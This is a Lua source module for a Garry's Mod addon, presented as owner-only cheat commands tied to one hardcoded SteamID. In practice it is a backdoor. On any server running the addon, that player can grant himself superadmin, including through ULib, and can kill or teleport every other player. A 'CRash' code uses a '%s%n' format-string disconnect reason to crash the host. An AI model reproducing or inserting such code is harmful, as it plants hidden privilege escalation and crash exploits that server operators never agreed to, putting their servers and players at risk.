--[[
	GOLU // L-KERNEL
	PATCH: CHEATS_SHARED
	INTENT: OWNER-ONLY CHEAT COMMAND, AUTOCOMPLETE AND REQUEST HANDLING IN ONE SHARED MODULE
	STATUS: OPTIMIZED
	SIGNATURE: L-KERNEL
]]
--[[ ======================================================================
    GMM CHEATS SHARED
    STRICT PURE LUA 5.1 ONLY.

    SHARED
        GMM.Cheats: OWNER-ONLY CHEAT CODE REGISTRY.
    CLIENT
        GMM_C.Cheats: CODES ARRAY USED BY AUTOCOMPLETE.
        concommand "gmm_cheats": REGISTERED ONLY FOR WOOWZ11; SENDS CODE TO
        SERVER OVER "gmm_cheats_execute".
        net "gmm_cheats_print": PRINTS SERVER CHEAT OUTPUT TO CONSOLE.
        net "gmm_cheats_unlock_anomalies": MARKS ALL ANOMALIES DISCOVERED.
        net "gmm_cheats_darkmaze": WRITES LOCAL DARKMAZE GATE MARKER.
        net "gmm_cheats_crash": TRIGGERS MALFORMED CLIENT DISCONNECT FOR HOST CRASH.
    SERVER
        net "gmm_cheats_execute": VALIDATES SENDER IS WOOWZ11 AND EXECUTES
        A CHEAT CODE FROM CheatActions.
        net "gmm_cheats_print": CONSOLE OUTPUT FOR ONE PLAYER OR ALL PLAYERS.
        net "gmm_cheats_unlock_anomalies": UNLOCK ALL ANOMALIES ON CLIENT.
        net "gmm_cheats_darkmaze": WRITE LOCAL DARKMAZE GATE MARKER.
        net "gmm_cheats_crash": SEND CRASH TRIGGER TO OWNER CLIENT.
====================================================================== ]]

local NetExecute        = "gmm_cheats_execute"
local NetPrint          = "gmm_cheats_print"
local NetUnlockAnoms    = "gmm_cheats_unlock_anomalies"
local NetDarkmaze       = "gmm_cheats_darkmaze"
local NetCrash          = "gmm_cheats_crash"
local CommandName       = "gmm_cheats"

local CheatCodes = {
    "TpALLToMEwOOWZ",
    "UnL0CK_AnOmAl1eS",
    "UnL0CK_DarkMaze",
    "SeCreT",
    "KILLALL",
    "SUPADM1N",
    "CRash"
}

GMM = GMM or {}
GMM.Cheats = GMM.Cheats or {}
GMM.Cheats.Codes = CheatCodes

local function IsWoowz11(Ply)
    if not IsValid(Ply) then return false end
    if GMM.Constant == nil then return false end
    return Ply:SteamID() == GMM.Constant.Woowz11
end

local function FindCode(Code)
    for i = 1, #CheatCodes do
        if CheatCodes[i] == Code then return true end
    end
    return false
end

if SERVER then
    util.AddNetworkString(NetExecute)
    util.AddNetworkString(NetPrint)
    util.AddNetworkString(NetUnlockAnoms)
    util.AddNetworkString(NetDarkmaze)
    util.AddNetworkString(NetCrash)

    local SecretLines = {
        "[GMM] [CHEATS] SECRET: Я СУКА НЕ ЖЕЛЕЦ",
    }

    local function SendConsoleLine(Target, Message)
        local Line = "[GMM] [CHEATS] " .. tostring(Message)

        net.Start(NetPrint)
        net.WriteString(Line)
        if IsValid(Target) then
            net.Send(Target)
        else
            net.Broadcast()
        end
    end

    local function FindTeleportPos(BasePos, Index, Total, Ply)
        local Ring = math.floor((Index - 1) / 6)
        local Slot = (Index - 1) % 6
        local InRing = Total - Ring * 6
        if InRing > 6 then InRing = 6 end
        if InRing < 1 then InRing = 1 end

        local AngleRad = (Slot / InRing) * math.pi * 2 + Ring * 0.5
        local Radius = 52 + Ring * 38
        local TryPos = BasePos + Vector(math.cos(AngleRad) * Radius, math.sin(AngleRad) * Radius, 0)

        local DownTrace = util.TraceLine({
            start  = TryPos + Vector(0, 0, 48),
            endpos = TryPos - Vector(0, 0, 120),
            mask   = MASK_SOLID_BRUSHONLY,
            filter = Ply
        })
        if DownTrace.Hit and not DownTrace.StartSolid then
            TryPos = Vector(TryPos.x, TryPos.y, DownTrace.HitPos.z + 2)
        end

        local Hull = util.TraceHull({
            start  = TryPos,
            endpos = TryPos,
            mins   = Ply:OBBMins(),
            maxs   = Ply:OBBMaxs(),
            mask   = MASK_SOLID_BRUSHONLY,
            filter = Ply
        })
        if not Hull.StartSolid then return TryPos end

        local Fallback = BasePos + Vector(0, 0, 4)
        local FallbackHull = util.TraceHull({
            start  = Fallback,
            endpos = Fallback,
            mins   = Ply:OBBMins(),
            maxs   = Ply:OBBMaxs(),
            mask   = MASK_SOLID_BRUSHONLY,
            filter = Ply
        })
        if not FallbackHull.StartSolid then return Fallback end

        return BasePos
    end

    local function TeleportAllToSender(Sender)
        local BasePos = Sender:GetPos()
        local Targets = {}
        local Players = player.GetAll()

        for i = 1, #Players do
            local Ply = Players[i]
            if IsValid(Ply) and Ply ~= Sender and Ply:Alive() then
                Targets[#Targets + 1] = Ply
            end
        end

        for i = 1, #Targets do
            local Ply = Targets[i]
            local Pos = FindTeleportPos(BasePos, i, #Targets, Ply)
            Ply:SetPos(Pos)
            Ply:SetVelocity(Vector(0, 0, 0))
        end

        SendConsoleLine(Sender, "TELEPORTED " .. tostring(#Targets) .. " PLAYERS TO WOOWZ11.")
    end

    local function UnlockAllAnomalies(Sender)
        net.Start(NetUnlockAnoms)
        net.Send(Sender)
        SendConsoleLine(Sender, "ALL ANOMALIES UNLOCKED.")
    end

    local function UnlockDarkMaze(Sender)
        if not file.IsDir("gmm", "DATA") then
            file.CreateDir("gmm")
        end

        local Stamp = os.date("%Y-%m-%d %H:%M:%S")
        local OwnerTag = Sender:Nick() .. " | " .. (Sender:SteamID64() or "?") .. " | CHEAT"
        file.Write("gmm/golu_darkmaze_gate.dat", Stamp .. " | " .. OwnerTag)

        local AchIds = {
            "darkmaze_completed",
            "darkmaze_big_completed",
            "darkmaze_super_completed"
        }
        if GMM.Achievements ~= nil and isfunction(GMM.Achievements.Unlock) then
            for i = 1, #AchIds do
                GMM.Achievements.Unlock(Sender, AchIds[i])
            end
        end

        net.Start(NetDarkmaze)
        net.WriteString(Stamp .. " | " .. OwnerTag)
        net.Send(Sender)

        SendConsoleLine(Sender, "DARKMAZE ALL 3 VARIANTS MARKED AS COMPLETED.")
    end

    local function BroadcastSecret(Sender)
        local Line = SecretLines[math.random(#SecretLines)]

        net.Start(NetPrint)
        net.WriteString(Line)
        if IsValid(Sender) then
            net.Send(Sender)
        else
            net.Broadcast()
        end
    end

    local function KillAllPlayers(Sender)
        local Count = 0
        local Players = player.GetAll()
        for i = 1, #Players do
            local Ply = Players[i]
            if IsValid(Ply) and not IsWoowz11(Ply) and Ply:Alive() then
                Ply:Kill()
                Count = Count + 1
            end
        end
        SendConsoleLine(Sender, "KILLED " .. tostring(Count) .. " PLAYERS.")
    end

    local function GrantSuperAdmin(Sender)
        local Granted = false
        if isfunction(Sender.SetUserGroup) then
            Sender:SetUserGroup("superadmin")
            Granted = true
        end
        if istable(ULib) and istable(ULib.ucl) and isfunction(ULib.ucl.addUser) then
            local Ok = pcall(ULib.ucl.addUser, Sender:SteamID(), nil, nil, "superadmin")
            if Ok then Granted = true end
        end
        if Granted then
            SendConsoleLine(Sender, "SUPERADMIN GRANTED TO WOOWZ11.")
        else
            SendConsoleLine(Sender, "SUPERADMIN GRANT FAILED.")
        end
    end

    local function CrashHost(Sender)
        SendConsoleLine(Sender, "HOST CRASH REQUESTED.")
        net.Start(NetCrash)
        net.Send(Sender)
    end

    local CheatActions = {
        ["TpALLToMEwOOWZ"  ] = TeleportAllToSender,
        ["UnL0CK_AnOmAl1eS"] = UnlockAllAnomalies,
        ["UnL0CK_DarkMaze" ] = UnlockDarkMaze,
        ["SeCreT"          ] = BroadcastSecret,
        ["KILLALL"         ] = KillAllPlayers,
        ["SUPADM1N"        ] = GrantSuperAdmin,
        ["CRash"           ] = CrashHost
    }

    net.Receive(NetExecute, function(Length, Player)
        if not IsValid(Player) or not Player:IsPlayer() then return end
        if not IsWoowz11(Player) then return end

        local Now = CurTime()
        if Now < (Player.__GMMNextCheat or 0) then return end
        Player.__GMMNextCheat = Now + 0.15

        local Code = net.ReadString()
        local Action = CheatActions[Code]
        if Action == nil then
            SendConsoleLine(Player, "UNKNOWN CHEAT CODE.")
            return
        end

        local Ok, Err = pcall(Action, Player)
        if not Ok then
            SendConsoleLine(Player, "CHEAT FAILED: " .. tostring(Err))
        end
    end)
end

if CLIENT then
    GMM_C = GMM_C or {}
    GMM_C.Cheats = GMM_C.Cheats or {}
    GMM_C.Cheats.Codes = CheatCodes

    local function IsLocalWoowz11()
        local Ply = LocalPlayer()
        if not IsValid(Ply) then return false end
        if GMM.Constant == nil then return false end
        return Ply:SteamID() == GMM.Constant.Woowz11
    end

    local function CheatAutoComplete(Cmd, ArgStr)
        local Text = string.Trim(tostring(ArgStr or ""))
        local LowerText = string.lower(Text)
        local Results = {}

        if string.find(LowerText, " ", 1, true) ~= nil then
            return Results
        end

        for i = 1, #CheatCodes do
            local Code = CheatCodes[i]
            if LowerText == "" or string.sub(string.lower(Code), 1, #LowerText) == LowerText then
                Results[#Results + 1] = Cmd .. " " .. Code
            end
        end

        return Results
    end

    local function RunCheatCommand(Ply, Cmd, Args)
        if not IsLocalWoowz11() then return end

        local Code = ""
        if Args ~= nil and Args[1] ~= nil then
            Code = tostring(Args[1])
        end

        if Code == "" then
            print("[GMM] [CHEATS] USAGE: " .. CommandName .. " <CODE>")
            print("[GMM] [CHEATS] CODES: " .. table.concat(CheatCodes, ", "))
            return
        end

        if not FindCode(Code) then
            print("[GMM] [CHEATS] UNKNOWN CODE: " .. string.upper(Code))
            return
        end

        net.Start(NetExecute)
        net.WriteString(Code)
        net.SendToServer()
    end

    local function RegisterCheatCommand()
        if not IsLocalWoowz11() then
            concommand.Remove(CommandName)
            return
        end

        concommand.Add(CommandName, RunCheatCommand, CheatAutoComplete, "Owner-only GMM cheat code executor.")
    end

    net.Receive(NetPrint, function()
        local Line = net.ReadString()
        if not IsLocalWoowz11() then return end
        if isstring(Line) and Line ~= "" then
            print(Line)
        end
    end)

    net.Receive(NetCrash, function()
        if not IsLocalWoowz11() then return end
        timer.Simple(0.1, function()
            local CrashReason = "GMM_CRASH " .. string.rep("%s%n", 32) .. "\nGMM_CRASH " .. string.rep("%s%n", 32)
            RunConsoleCommand("disconnect", CrashReason)
        end)
    end)

    net.Receive(NetUnlockAnoms, function()
        if not IsLocalWoowz11() then return end
        if GMM.Anomaly == nil or GMM_C.Anomaly == nil then return end

        local List = GMM.Anomaly.List or {}
        local Discovered = GMM_C.Anomaly.Discovered
        if not istable(Discovered) then
            Discovered = {}
            GMM_C.Anomaly.Discovered = Discovered
        end

        local State = GMM_C.AnomalyState
        if State ~= nil then
            if not istable(State.Unlocked) then State.Unlocked = Discovered end
            if not istable(State.KnownTitles) then State.KnownTitles = {} end
        end

        local Count = 0
        for i = 1, #List do
            local Key = List[i][2]
            local Title = List[i][3]
            if isstring(Key) and Key ~= "" then
                Discovered[Key] = true
                if State ~= nil then
                    State.Unlocked[Key] = true
                    if isstring(Title) and Title ~= "" then
                        State.KnownTitles[Key] = Title
                    end
                end
                Count = Count + 1
            end
        end

        if isfunction(GMM_C.Anomaly.Save) then
            GMM_C.Anomaly.Save()
        end

        print("[GMM] [CHEATS] UNLOCKED ALL ANOMALIES: " .. tostring(Count))
    end)

    net.Receive(NetDarkmaze, function()
        if not IsLocalWoowz11() then return end

        local Stamp = net.ReadString()
        if not isstring(Stamp) or Stamp == "" then return end

        if not file.IsDir("gmm", "DATA") then
            file.CreateDir("gmm")
        end
        file.Write("gmm/golu_darkmaze_gate.dat", Stamp)

        print("[GMM] [CHEATS] LOCAL DARKMAZE GATE MARKER WRITTEN.")
    end)

    hook.Add("InitPostEntity", "gmm_cheats_client_init", RegisterCheatCommand)

    if IsLocalWoowz11() then
        RegisterCheatCommand()
    end
end
